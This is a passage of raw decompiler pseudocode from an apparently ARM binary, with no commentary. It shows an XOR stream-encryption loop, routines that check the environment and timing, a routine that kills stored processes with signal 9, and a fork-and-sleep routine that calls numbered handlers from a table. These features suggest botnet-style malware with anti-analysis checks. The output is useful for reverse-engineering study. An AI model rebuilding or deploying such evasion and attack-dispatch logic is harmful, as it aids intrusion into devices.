    if (param_6 != 0) {
      uVar5 = 1;
    }
    if (param_5 == 0) {
      uVar4 = uVar5 & 1;
    }
    else {
      uVar4 = 0;
    }
    if (uVar4 == 0) {
      local_38 = param_4;
      if (param_4 != 0) {
        local_38 = 1;
      }
      if (param_3 != 0) {
        local_38 = 0;
      }
      if (local_38 == 0) {
        local_34 = local_38;
        local_30 = local_38;
        local_2c = local_38;
        FUN_00008278(param_1,auStack_158);
        FUN_00008b5c(auStack_158,&local_38,&local_38);
        thunk_FUN_0003cfdc(&local_48,param_2,0xc);
        local_3c = 0x1000000;
        local_58[0] = local_48;
        local_58[1] = uStack_44;
        local_58[2] = uStack_40;
        acStack_4c[0] = '\0';
        acStack_4c[1] = '\0';
        acStack_4c[2] = '\0';
        acStack_4c[3] = '\x01';
        if (uVar5 != 0) {
          uVar5 = 0;
          do {
            uVar4 = param_6 - uVar5;
            if (0xf < uVar4) {
              uVar4 = 0x10;
            }
            iVar2 = 0xf;
            do {
              cVar3 = *(char *)(iVar2 + (int)local_58) + '\x01';
              *(char *)(iVar2 + (int)local_58) = cVar3;
              iVar2 = iVar2 + -1;
              if (cVar3 != '\0') break;
            } while (iVar2 != 0xb);
            FUN_00008b5c(auStack_158,local_58,local_68);
            if (uVar4 != 0) {
              uVar1 = 0;
              do {
                *(byte *)(uVar1 + param_7 + uVar5) =
                     local_68[uVar1] ^ *(byte *)(uVar1 + param_5 + uVar5);
                uVar1 = uVar1 + 1;
              } while (uVar1 != uVar4);
            }
            uVar5 = uVar5 + uVar4;
          } while (uVar5 < param_6);
        }
        FUN_000099bc(auStack_158,&local_38,&local_48,param_3,param_4,param_7,param_6,param_8);
        return 0;
      }
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_0000a1e0 @ 0000a1e0
// ---------------------------------------------------------

int FUN_0000a1e0(void)

{
  int iVar1;
  
  iVar1 = *DAT_0000a1f4;
  if (iVar1 != 0) {
    iVar1 = 1;
  }
  return iVar1;
}

// ---------------------------------------------------------
// Function: FUN_0000a1f8 @ 0000a1f8
// ---------------------------------------------------------

void FUN_0000a1f8(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int local_2f4;
  undefined1 auStack_2ec [512];
  undefined1 auStack_ec [64];
  undefined1 auStack_ac [64];
  undefined1 auStack_6c [64];
  int local_2c [2];
  
  iVar1 = FUN_00041504();
  if (1 < iVar1) {
    local_2f4 = 0;
    while( true ) {
      FUN_00044878(auStack_6c,0x40,DAT_0000a36c,iVar1);
      iVar2 = FUN_0004cec0(auStack_6c);
      if (iVar2 < 0) break;
      iVar3 = FUN_0004cfe0(iVar2,auStack_ac,0x3f);
      FUN_0004ce30(iVar2);
      if (iVar3 < 1) {
        return;
      }
      auStack_ac[iVar3] = 0;
      iVar2 = FUN_0000aac8(auStack_ac);
      if (iVar2 != 0) {
        iVar1 = FUN_000420dc(0,0x40,DAT_0000a370,iVar1);
        *DAT_0000a378 = iVar1 + 0x3c;
        return;
      }
      local_2c[0] = iVar2;
      FUN_00044878(auStack_ec);
      iVar1 = FUN_0004cec0(auStack_ec,0);
      if (iVar1 < 0) {
        return;
      }
      iVar2 = FUN_0004cfe0(iVar1,auStack_2ec,0x1ff);
      FUN_0004ce30(iVar1);
      if (iVar2 < 1) {
        return;
      }
      auStack_2ec[iVar2] = 0;
      iVar1 = FUN_000482ac(auStack_2ec,0x29);
      if (iVar1 == 0) {
        return;
      }
      iVar1 = FUN_000466d0(iVar1 + 1,DAT_0000a374,local_2c);
      if (iVar1 != 1) {
        return;
      }
      iVar3 = local_2f4 + 1;
      iVar2 = iVar3;
      if (2 < iVar3) {
        iVar2 = 0;
      }
      if (iVar3 == 2 || local_2f4 + -1 < 0 != SBORROW4(iVar3,2)) {
        iVar2 = 1;
      }
      if (local_2c[0] < 2) {
        iVar2 = 0;
      }
      iVar1 = local_2c[0];
      local_2f4 = iVar3;
      if (iVar2 == 0) {
        return;
      }
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000a37c @ 0000a37c
// ---------------------------------------------------------

undefined4 FUN_0000a37c(int param_1,int param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined1 auStack_220 [512];
  
  iVar1 = DAT_0000a43c;
  iVar5 = 0;
  do {
    iVar2 = FUN_00044828(*(undefined4 *)(iVar5 + iVar1),DAT_0000a440);
    if (iVar2 != 0) {
      while (iVar3 = FUN_00046c64(auStack_220,0x200,iVar2), iVar3 != 0) {
        iVar3 = FUN_00048388(auStack_220,DAT_0000a444);
        if ((iVar3 != 0) && (0 < param_2)) {
          iVar3 = 0;
          do {
            iVar4 = FUN_00048388(auStack_220,*(undefined4 *)(param_1 + iVar3 * 4));
            iVar3 = iVar3 + 1;
            if (iVar4 != 0) {
              FUN_000444bc(iVar2);
              return 1;
            }
          } while (iVar3 != param_2);
        }
      }
      FUN_000444bc(iVar2);
    }
    iVar5 = iVar5 + 4;
  } while (iVar5 != 8);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0000a448 @ 0000a448
// ---------------------------------------------------------

uint FUN_0000a448(void)

{
  int *piVar1;
  uint *puVar2;
  undefined1 uVar3;
  int iVar4;
  undefined1 *puVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  uint uVar10;
  undefined1 *extraout_r1;
  undefined1 *puVar11;
  bool bVar12;
  undefined8 uVar13;
  undefined1 auStack_404 [512];
  undefined1 auStack_204 [10];
  undefined1 auStack_1fa [246];
  undefined1 auStack_104 [16];
  uint local_f4;
  uint local_d0;
  undefined1 auStack_c4 [64];
  undefined1 auStack_84 [64];
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  int local_30;
  int local_2c;
  int local_28;
  int local_24;
  
  local_44 = 0;
  local_40 = 0;
  local_3c = 0;
  local_38 = 0;
  local_34 = 0;
  uVar3 = FUN_0000a37c(DAT_0000a7fc,4);
  local_38._0_3_ = CONCAT12(uVar3,(undefined2)local_38);
  uVar3 = FUN_0000a37c(DAT_0000a800,2);
  puVar11 = auStack_404;
  local_38 = CONCAT13(uVar3,(undefined3)local_38);
  iVar4 = FUN_00041cbc(DAT_0000a804,puVar11,0x1ff);
  if (iVar4 < 1) {
    uVar3 = 0;
  }
  else {
    auStack_404[iVar4] = 0;
    iVar4 = FUN_000482ac(puVar11,0x2f);
    if (iVar4 != 0) {
      puVar11 = (undefined1 *)(iVar4 + 1);
    }
    puVar5 = (undefined1 *)FUN_00048388(puVar11,DAT_0000a808);
    if (puVar11 == puVar5) {
      uVar3 = 1;
    }
    else {
      uVar3 = 0;
    }
  }
  local_34 = CONCAT31(local_34._1_3_,uVar3);
  uVar13 = FUN_0004269c(DAT_0000a80c);
  iVar4 = (int)uVar13;
  puVar11 = (undefined1 *)((ulonglong)uVar13 >> 0x20);
  if (iVar4 == 0) {
    uVar3 = 0;
  }
  else {
    do {
      do {
        do {
          do {
            uVar13 = FUN_00042810(iVar4,puVar11);
            iVar6 = (int)uVar13;
            if (iVar6 == 0) {
              uVar3 = 0;
              goto LAB_0000a59c;
            }
            puVar11 = (undefined1 *)((ulonglong)uVar13 >> 0x20);
          } while (9 < *(byte *)(iVar6 + 0xb) - 0x30);
          FUN_00044878(auStack_84,0x40,DAT_0000a810,iVar6 + 0xb);
          iVar6 = FUN_0004cec0(auStack_84,0);
          puVar11 = auStack_c4;
        } while (iVar6 < 0);
        iVar7 = FUN_0004cfe0(iVar6,auStack_c4,0x3f);
        FUN_0004ce30(iVar6);
        puVar11 = extraout_r1;
      } while (iVar7 < 1);
      auStack_c4[iVar7] = 0;
      uVar13 = FUN_0000acb0(auStack_c4);
      puVar11 = (undefined1 *)((ulonglong)uVar13 >> 0x20);
    } while ((int)uVar13 == 0);
    uVar3 = 1;
LAB_0000a59c:
    FUN_000424bc(iVar4);
  }
  local_38._0_2_ = CONCAT11(uVar3,(undefined1)local_38);
  iVar4 = FUN_00044828(DAT_0000a814,DAT_0000a818);
  if (iVar4 == 0) {
    uVar3 = 0;
  }
  else {
    do {
      iVar6 = FUN_00046c64(auStack_204,0x100,iVar4);
      if (iVar6 == 0) {
        uVar3 = 0;
        goto LAB_0000a608;
      }
      iVar6 = FUN_00048014(auStack_204,DAT_0000a81c,10);
    } while (iVar6 != 0);
    iVar6 = FUN_0004ba44(auStack_1fa);
    if (iVar6 < 2) {
      uVar3 = 0;
    }
    else {
      uVar3 = 1;
    }
LAB_0000a608:
    FUN_000444bc(iVar4);
  }
  local_38 = CONCAT31(local_38._1_3_,uVar3);
  local_40 = FUN_0004b584(DAT_0000a820);
  local_3c = FUN_0004b584(DAT_0000a824);
  iVar4 = FUN_0004209c(auStack_104);
  if (iVar4 == 0) {
    iVar4 = FUN_0004c05c(0x54);
    bVar12 = (int)((ulonglong)local_f4 * (ulonglong)local_d0 >> 0x20) != 0;
    if ((bVar12) || ((!bVar12 && (0x1fffffff < (uint)((ulonglong)local_f4 * (ulonglong)local_d0)))))
    {
      bVar12 = false;
    }
    else {
      bVar12 = iVar4 < 2;
    }
  }
  else {
    bVar12 = false;
  }
  local_34._0_2_ = CONCAT11(bVar12,(undefined1)local_34);
  iVar4 = FUN_0004137c(1,&local_28);
  if (iVar4 == 0) {
    FUN_0004c680(100000);
    iVar4 = FUN_0004137c(1,&local_30);
    if (iVar4 == 0) {
      bVar12 = ((int)((longlong)DAT_0000a834 * (longlong)(local_2c - local_24) >> 0x32) -
               (local_2c - local_24 >> 0x1f)) + (local_30 - local_28) * 1000 < 0x32;
      goto LAB_0000a65c;
    }
  }
  bVar12 = false;
LAB_0000a65c:
  local_34._0_3_ = CONCAT12(bVar12,(undefined2)local_34);
  uVar8 = FUN_0000ad28(&local_44);
  iVar4 = FUN_000420dc(0);
  piVar1 = DAT_0000a828;
  iVar6 = *DAT_0000a828;
  if (((iVar6 == 0) || (iVar4 < iVar6)) || (299 < iVar4 - iVar6)) {
    iVar6 = FUN_00044828(DAT_0000a82c,DAT_0000a818);
    if (iVar6 == 0) {
      uVar10 = 0;
    }
    else {
      iVar7 = FUN_0004a144(0x20001);
      if (iVar7 == 0) {
        FUN_000444bc(iVar6);
        uVar10 = 0;
      }
      else {
        iVar9 = FUN_00046e9c(iVar7,1,0x20000,iVar6);
        FUN_000444bc(iVar6);
        *(undefined1 *)(iVar7 + iVar9) = 0;
        uVar10 = FUN_0000a9fc(iVar7);
        FUN_0004b1e0(iVar7);
      }
    }
    puVar2 = DAT_0000a830;
    *piVar1 = iVar4;
    *puVar2 = uVar10;
  }
  else {
    uVar10 = *DAT_0000a830;
  }
  return uVar10 | uVar8;
}

// ---------------------------------------------------------
// Function: FUN_0000a838 @ 0000a838
// ---------------------------------------------------------

void FUN_0000a838(void)

{
  int iVar1;
  int iVar2;
  
  iVar1 = FUN_000420dc(0);
  if (((*DAT_0000a8b0 == 0) || (*DAT_0000a8b0 <= iVar1)) &&
     ((iVar2 = *DAT_0000a8b4, iVar2 == 0 || ((iVar1 < iVar2 || (0x1d < iVar1 - iVar2)))))) {
    *DAT_0000a8b4 = iVar1;
    FUN_0000a448();
    iVar1 = FUN_0000a9c4();
    if (iVar1 != 0) {
      iVar1 = 1;
    }
    *DAT_0000a8b8 = iVar1;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000a8bc @ 0000a8bc
// ---------------------------------------------------------

void FUN_0000a8bc(void)

{
  int iVar1;
  int iVar2;
  
  iVar1 = FUN_000420dc(0);
  if (((*DAT_0000a934 == 0) || (*DAT_0000a934 <= iVar1)) &&
     ((iVar2 = *DAT_0000a938, iVar2 == 0 || ((iVar1 < iVar2 || (0x1d < iVar1 - iVar2)))))) {
    *DAT_0000a938 = iVar1;
    FUN_0000a448();
    iVar1 = FUN_0000a9c4();
    if (iVar1 != 0) {
      iVar1 = 1;
    }
    *DAT_0000a93c = iVar1;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000a940 @ 0000a940
// ---------------------------------------------------------

void FUN_0000a940(void)

{
  int iVar1;
  int iVar2;
  
  iVar1 = FUN_000420dc(0);
  if (((*DAT_0000a9b8 == 0) || (*DAT_0000a9b8 <= iVar1)) &&
     ((iVar2 = *DAT_0000a9bc, iVar2 == 0 || ((iVar1 < iVar2 || (0x1d < iVar1 - iVar2)))))) {
    *DAT_0000a9bc = iVar1;
    FUN_0000a448();
    iVar1 = FUN_0000a9c4();
    if (iVar1 != 0) {
      iVar1 = 1;
    }
    *DAT_0000a9c0 = iVar1;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000a9c4 @ 0000a9c4
// ---------------------------------------------------------

bool FUN_0000a9c4(uint param_1)

{
  int iVar1;
  uint uVar2;
  
  param_1 = param_1 & 0xf98;
  if (param_1 != 0) {
    iVar1 = 0;
    do {
      uVar2 = param_1 & 1;
      param_1 = param_1 >> 1;
      iVar1 = iVar1 + uVar2;
    } while (param_1 != 0);
    return 1 < iVar1;
  }
  return false;
}

// ---------------------------------------------------------
// Function: FUN_0000a9fc @ 0000a9fc
// ---------------------------------------------------------

undefined4 FUN_0000a9fc(char *param_1)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  char *pcVar7;
  
  iVar1 = DAT_0000aac4;
  if ((param_1 != (char *)0x0) && (*param_1 != '\0')) {
    iVar5 = *DAT_0000aac0;
    iVar3 = 0;
    do {
      iVar4 = *(int *)(iVar3 + iVar1);
      uVar2 = FUN_00047ca0(iVar4);
      if (uVar2 != 0) {
        uVar6 = 0;
        pcVar7 = param_1;
LAB_0000aa9c:
        do {
          if (uVar6 < uVar2) {
            if ((byte)pcVar7[uVar6] == 0) break;
            if (*(short *)((uint)(byte)pcVar7[uVar6] * 2 + iVar5) ==
                *(short *)((uint)*(byte *)(iVar4 + uVar6) * 2 + iVar5)) {
              uVar6 = uVar6 + 1;
              goto LAB_0000aa9c;
            }
          }
          if (uVar6 == uVar2) {
            return 0x80;
          }
          uVar6 = 0;
          pcVar7 = pcVar7 + 1;
        } while (*pcVar7 != '\0');
      }
      iVar3 = iVar3 + 4;
    } while (iVar3 != 0x24);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0000aac8 @ 0000aac8
// ---------------------------------------------------------

undefined4 FUN_0000aac8(int param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  
  if (param_1 == 0) {
LAB_0000ac7c:
    uVar4 = 0;
  }
  else {
    iVar2 = FUN_00047ca0(DAT_0000ac94);
    iVar3 = FUN_00048014(param_1,DAT_0000ac94,iVar2);
    if ((iVar3 != 0) ||
       ((cVar1 = *(char *)(param_1 + iVar2), cVar1 != '\n' && cVar1 != '\0' && (cVar1 != ' ')))) {
      iVar2 = FUN_00047ca0(DAT_0000ac98);
      iVar3 = FUN_00048014(param_1,DAT_0000ac98,iVar2);
      if ((iVar3 != 0) ||
         ((cVar1 = *(char *)(param_1 + iVar2), cVar1 != '\n' && cVar1 != '\0' && (cVar1 != ' ')))) {
        iVar2 = FUN_00047ca0(DAT_0000ac9c);
        iVar3 = FUN_00048014(param_1,DAT_0000ac9c,iVar2);
        if ((iVar3 != 0) ||
           ((cVar1 = *(char *)(param_1 + iVar2), cVar1 != '\n' && cVar1 != '\0' && (cVar1 != ' '))))
        {
          iVar2 = FUN_00047ca0(DAT_0000aca0);
          iVar3 = FUN_00048014(param_1,DAT_0000aca0,iVar2);
          if ((iVar3 != 0) ||
             ((cVar1 = *(char *)(param_1 + iVar2), cVar1 != '\n' && cVar1 != '\0' && (cVar1 != ' '))
             )) {
            iVar2 = FUN_00047ca0(DAT_0000aca4);
            iVar3 = FUN_00048014(param_1,DAT_0000aca4,iVar2);
            if ((iVar3 != 0) ||
               ((cVar1 = *(char *)(param_1 + iVar2), cVar1 != '\n' && cVar1 != '\0' &&
                (cVar1 != ' ')))) {
              iVar2 = FUN_00047ca0(DAT_0000aca8);
              iVar3 = FUN_00048014(param_1,DAT_0000aca8,iVar2);
              if ((iVar3 != 0) ||
                 ((cVar1 = *(char *)(param_1 + iVar2), cVar1 != '\n' && cVar1 != '\0' &&
                  (cVar1 != ' ')))) {
                iVar2 = FUN_00047ca0(DAT_0000acac);
                iVar3 = FUN_00048014(param_1,DAT_0000acac,iVar2);
                if ((iVar3 != 0) ||
                   ((cVar1 = *(char *)(param_1 + iVar2), cVar1 != '\n' && cVar1 != '\0' &&
                    (cVar1 != ' ')))) goto LAB_0000ac7c;
              }
            }
          }
        }
      }
    }
    uVar4 = 1;
  }
  return uVar4;
}

// ---------------------------------------------------------
// Function: FUN_0000acb0 @ 0000acb0
// ---------------------------------------------------------

undefined4 FUN_0000acb0(int param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int iVar6;
  
  iVar2 = DAT_0000ad24;
  if (param_1 != 0) {
    iVar6 = 0;
    do {
      uVar5 = *(undefined4 *)(iVar6 + iVar2);
      iVar3 = FUN_00047ca0(uVar5);
      iVar4 = FUN_00048014(param_1,uVar5,iVar3);
      iVar6 = iVar6 + 4;
      if ((iVar4 == 0) &&
         ((cVar1 = *(char *)(param_1 + iVar3), cVar1 == '\n' || cVar1 == '\0' || (cVar1 == ' ')))) {
        return 1;
      }
    } while (iVar6 != 0x60);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0000ad28 @ 0000ad28
// ---------------------------------------------------------

uint FUN_0000ad28(undefined4 *param_1)

{
  int *piVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  char *pcVar5;
  int iVar6;
  uint uVar7;
  char *pcVar8;
  bool bVar9;
  
  piVar1 = DAT_0000aea0;
  if (param_1 == (undefined4 *)0x0) {
    uVar2 = 0;
  }
  else {
    pcVar5 = (char *)*param_1;
    if ((pcVar5 != (char *)0x0) && (*pcVar5 != '\0')) {
      iVar6 = 0;
      iVar4 = *DAT_0000aea0;
      iVar3 = *DAT_0000aea4;
      uVar2 = FUN_00047ca0(iVar4);
      if (uVar2 != 0) {
        uVar7 = 0;
        pcVar8 = pcVar5;
        goto LAB_0000ae44;
      }
LAB_0000ae1c:
      iVar6 = iVar6 + 4;
      if (iVar6 != 0x24) {
        iVar4 = *(int *)(iVar6 + (int)piVar1);
        uVar2 = FUN_00047ca0(iVar4);
        if (uVar2 != 0) {
          uVar7 = 0;
          pcVar8 = pcVar5;
LAB_0000ae44:
          do {
            if (uVar7 < uVar2) {
              if ((byte)pcVar8[uVar7] == 0) break;
              if (*(short *)((uint)(byte)pcVar8[uVar7] * 2 + iVar3) ==
                  *(short *)((uint)*(byte *)(iVar4 + uVar7) * 2 + iVar3)) {
                uVar7 = uVar7 + 1;
                goto LAB_0000ae44;
              }
            }
            bVar9 = uVar7 == uVar2;
            uVar7 = 0;
            if (bVar9) {
              uVar2 = 0x80;
              goto LAB_0000ad58;
            }
            pcVar8 = pcVar8 + 1;
          } while (*pcVar8 != '\0');
        }
        goto LAB_0000ae1c;
      }
    }
    uVar2 = 0;
LAB_0000ad58:
    if (*(char *)((int)param_1 + 0xe) != '\0') {
      uVar2 = uVar2 | 0x100;
    }
    if (*(char *)((int)param_1 + 0xf) != '\0') {
      uVar2 = uVar2 | 0x200;
    }
    if (*(char *)(param_1 + 4) != '\0') {
      uVar2 = uVar2 | 0x400;
    }
    if (*(char *)((int)param_1 + 0xd) != '\0') {
      uVar2 = uVar2 | 8;
    }
    if (*(char *)(param_1 + 3) != '\0') {
      uVar2 = uVar2 | 0x10;
    }
    if ((((char *)param_1[1] != (char *)0x0) && (*(char *)param_1[1] != '\0')) ||
       (((char *)param_1[2] != (char *)0x0 && (*(char *)param_1[2] != '\0')))) {
      uVar2 = uVar2 | 0x20;
    }
    if (*(char *)((int)param_1 + 0x11) != '\0') {
      uVar2 = uVar2 | 0x40;
    }
    if (*(char *)((int)param_1 + 0x12) != '\0') {
      uVar2 = uVar2 | 0x800;
    }
  }
  return uVar2;
}

// ---------------------------------------------------------
// Function: FUN_0000aea8 @ 0000aea8
// ---------------------------------------------------------

undefined4 FUN_0000aea8(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar2 = 0;
      puVar1 = param_2 + 2;
      do {
        param_2 = puVar1;
        iVar2 = iVar2 + 1;
        if (param_1 == iVar2) {
          return param_4;
        }
        puVar1 = param_2 + 2;
      } while (*(byte *)(param_2 + 1) != param_3);
    }
    param_4 = *param_2;
  }
  return param_4;
}

// ---------------------------------------------------------
// Function: FUN_0000af04 @ 0000af04
// ---------------------------------------------------------

void FUN_0000af04(void)

{
  int *piVar1;
  int iVar2;
  
  piVar1 = DAT_0000b0f8;
  if (*DAT_0000b0f8 == 0) {
    iVar2 = DAT_0000b0f8[1];
    *DAT_0000b0f8 = 0;
  }
  else {
    FUN_0004178c(*DAT_0000b0f8,9);
    iVar2 = piVar1[1];
    *piVar1 = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[2];
    piVar1[1] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[2];
    piVar1[1] = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[3];
    piVar1[2] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[3];
    piVar1[2] = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[4];
    piVar1[3] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[4];
    piVar1[3] = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[5];
    piVar1[4] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[5];
    piVar1[4] = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[6];
    piVar1[5] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[6];
    piVar1[5] = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[7];
    piVar1[6] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[7];
    piVar1[6] = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[8];
    piVar1[7] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[8];
    piVar1[7] = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[9];
    piVar1[8] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[9];
    piVar1[8] = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[10];
    piVar1[9] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[10];
    piVar1[9] = 0;
  }
  if (iVar2 == 0) {
    iVar2 = piVar1[0xb];
    piVar1[10] = 0;
  }
  else {
    FUN_0004178c(iVar2,9);
    iVar2 = piVar1[0xb];
    piVar1[10] = 0;
  }
  if (iVar2 != 0) {
    FUN_0004178c(iVar2,9);
  }
  piVar1[0xb] = 0;
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000b0fc @ 0000b0fc
// ---------------------------------------------------------

void FUN_0000b0fc(int param_1,uint param_2,int param_3,int param_4,undefined1 param_5,
                 undefined4 param_6)

{
  undefined4 *puVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  undefined4 uVar6;
  uint extraout_r1;
  int iVar7;
  uint uVar8;
  int iVar9;
  undefined4 *puVar10;
  undefined4 *extraout_r12;
  uint local_a8 [33];
  
  puVar10 = DAT_0000b4c0;
  iVar9 = 0;
  if (param_1 < 1) {
    param_1 = 1;
  }
  iVar7 = 0;
  do {
    while ((*(int *)(iVar7 + (int)puVar10) != 0 &&
           ((iVar2 = FUN_0004178c(*(int *)(iVar7 + (int)puVar10),0), iVar2 == 0 ||
            (piVar4 = (int *)FUN_00042ab8(), *piVar4 != 3))))) {
      iVar9 = iVar9 + 1;
      iVar7 = iVar7 + 4;
      if (iVar7 == 0x30) goto LAB_0000b16c;
    }
    iVar7 = iVar7 + 4;
  } while (iVar7 != 0x30);
LAB_0000b16c:
  iVar7 = FUN_0002d6a4();
  if (iVar7 < 1) {
    iVar7 = 1;
  }
  else if (0xb < iVar7) {
    iVar7 = 0xc;
  }
  iVar2 = FUN_0002d6b4();
  if (((iVar2 != 0) && (iVar9 < iVar7)) &&
     (iVar9 = FUN_0004c740(), piVar4 = DAT_0000b4c4, iVar9 != -1)) {
    if (iVar9 < 1) {
      if (-1 < *DAT_0000b4c4) {
        FUN_0004ce30();
      }
      *piVar4 = -1;
      iVar7 = FUN_0004cba4();
      uVar8 = param_2 ^ DAT_0000b4c8 ^ iVar7 << 0xb;
      if (param_3 != 0) {
        iVar2 = 0;
        iVar7 = param_4;
        do {
          iVar2 = iVar2 + 1;
          uVar8 = ((uVar8 ^ *(uint *)(iVar7 + 0x10)) * 0x1000193 ^ (uint)*(byte *)(iVar7 + 0x14)) *
                  0x1000193;
          iVar7 = iVar7 + 0x18;
        } while (iVar2 != param_3);
      }
      uVar5 = FUN_000420dc(0);
      uVar8 = (uVar5 ^ uVar8) * 0x1000193;
      FUN_0004c680(uVar8 + (uint)((ulonglong)uVar8 * (ulonglong)DAT_0000b4cc >> 0x33) * -900000);
      iVar7 = FUN_0004c740();
      if (iVar7 == -1) goto LAB_0000b498;
      if (iVar7 != 0) {
        iVar9 = FUN_0004c05c(0x54);
        if (1 < iVar9) {
          iVar7 = 4;
          local_a8[0] = 0;
          do {
            *(undefined4 *)(iVar7 + (int)local_a8) = 0;
            iVar7 = iVar7 + 4;
          } while (iVar7 != 0x80);
          uVar6 = FUN_0004cba4();
          FUN_0003e4c4(uVar6,iVar9);
          if (extraout_r1 < 0x400) {
            local_a8[extraout_r1 >> 5] = local_a8[extraout_r1 >> 5] | 1 << (extraout_r1 & 0x1f);
          }
          FUN_000410a0(0xf1,0,0x80,local_a8);
        }
        if (*DAT_0000b4d0 == 0) goto LAB_0000b498;
        puVar10 = *(undefined4 **)*DAT_0000b4d4;
        if (*(byte *)(puVar10 + 1) != param_2) {
          uVar8 = 0;
          do {
            uVar8 = uVar8 + 1;
            if (uVar8 == *DAT_0000b4d0) goto LAB_0000b498;
            puVar10 = (undefined4 *)((int *)*DAT_0000b4d4)[uVar8];
          } while (*(byte *)(puVar10 + 1) != param_2);
        }
        do {
          (*(code *)*puVar10)(param_3,param_4,param_5,param_6);
LAB_0000b498:
          FUN_0004bd6c(0);
          puVar10 = extraout_r12;
        } while( true );
      }
      FUN_0004ccdc(param_1);
      uVar6 = FUN_00041504();
      FUN_0004178c(uVar6,9);
      FUN_0004bd6c(0);
    }
    else {
      iVar7 = 0;
      param_3 = -1;
      iVar2 = 0;
      do {
        while (puVar1 = DAT_0000b4c0, iVar3 = *(int *)(iVar2 + (int)puVar10), iVar3 == 0) {
LAB_0000b1e4:
          if (iVar3 == 0 && param_3 == -1) {
            param_3 = iVar7;
          }
          iVar7 = iVar7 + 1;
          iVar2 = iVar2 + 4;
          if (iVar7 == 0xc) goto LAB_0000b240;
        }
        iVar3 = FUN_0004178c(iVar3,0);
        if (iVar3 == 0) {
          iVar3 = *(int *)(iVar2 + (int)puVar1);
        }
        else {
          piVar4 = (int *)FUN_00042ab8();
          if (*piVar4 == 3) {
            iVar3 = 0;
            *(undefined4 *)(iVar2 + (int)puVar1) = 0;
            goto LAB_0000b1e4;
          }
          iVar3 = *(int *)(iVar2 + (int)puVar1);
        }
        if (iVar3 == 0 && param_3 == -1) {
          param_3 = iVar7;
        }
        iVar7 = iVar7 + 1;
        iVar2 = iVar2 + 4;
      } while (iVar7 != 0xc);
LAB_0000b240:
      if (param_3 != -1) {
        puVar10[param_3] = iVar9;
        return;
      }
    }
    FUN_0004178c(*puVar10,9);
    puVar10[param_3 + 1] = iVar9;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000b4d8 @ 0000b4d8
// ---------------------------------------------------------

void FUN_0000b4d8(byte *param_1,uint param_2)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  int iVar6;
  undefined2 *puVar7;
  int iVar8;
  undefined4 *puVar9;
  undefined2 *puVar10;
  uint uVar11;
  uint uVar12;
  byte *pbVar13;
  byte *pbVar14;
  int *piVar15;
  uint uVar16;
  uint local_3c;
  int *local_34;
  undefined4 local_2c [2];
  
  if ((param_1 != (byte *)0x0) && (3 < param_2)) {
    bVar1 = *param_1;
    bVar2 = param_1[1];
    bVar3 = param_1[2];
    bVar4 = param_1[3];
    if ((param_2 != 4) &&
       ((bVar5 = param_1[4], param_2 != 5 && (uVar16 = (uint)param_1[5], uVar16 - 1 < 0x10)))) {
      param_2 = param_2 - 6;
      if ((uVar16 * 5 <= param_2) &&
         (puVar7 = (undefined2 *)FUN_0004aa7c(uVar16,0x18), puVar7 != (undefined2 *)0x0)) {
        param_1 = param_1 + 6;
        puVar10 = puVar7;
        pbVar14 = param_1;
        pbVar13 = param_1;
        if (uVar16 != 0) {
          do {
            local_2c[0] = 0;
            FUN_0003cdb0(local_2c,pbVar13,4);
            *(undefined4 *)(puVar10 + 8) = local_2c[0];
            pbVar14 = pbVar13 + 5;
            *(byte *)(puVar10 + 10) = pbVar13[4];
            *(undefined4 *)(puVar10 + 2) = local_2c[0];
            *puVar10 = 2;
            param_2 = param_2 - 5;
            puVar10 = puVar10 + 0xc;
            pbVar13 = pbVar14;
          } while (pbVar14 != param_1 + uVar16 * 5);
        }
        if (param_2 == 0) {
          uVar12 = 0;
          piVar15 = (int *)0x0;
        }
        else {
          uVar12 = (uint)*pbVar14;
          if (uVar12 < 0x21) {
            if (uVar12 == 0) {
